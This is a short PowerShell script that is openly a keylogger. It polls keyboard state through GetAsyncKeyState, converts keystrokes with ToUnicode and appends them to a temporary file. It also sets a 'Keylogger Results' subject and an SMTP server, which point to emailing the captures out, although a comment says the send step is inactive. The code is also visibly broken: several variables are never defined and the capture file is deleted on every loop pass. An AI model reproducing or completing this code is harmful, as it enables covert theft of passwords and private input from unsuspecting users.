$Subject = 'Keylogger Results'
$SMTPServer = 'smtp.operator.net'
function Start-KeyLogger($Path="$env:TEMP\capture.txt") {
  while ($true) {
    for ($key = 9; $key -le 254; $key++) {
      $state = $Native::GetAsyncKeyState($key)
      if ($state -eq -32767) {
        $ok = $Native::ToUnicode($key, $scan, $keyboard, $character, 8, 0)
        if ($ok) { [System.IO.File]::AppendAllText($Path, $character) }
      }
    }
    Remove-Item -Path $Path -Force
  }
}
# Send-MailMessage is deliberately inactive: no delivery is claimed.
Start-KeyLogger
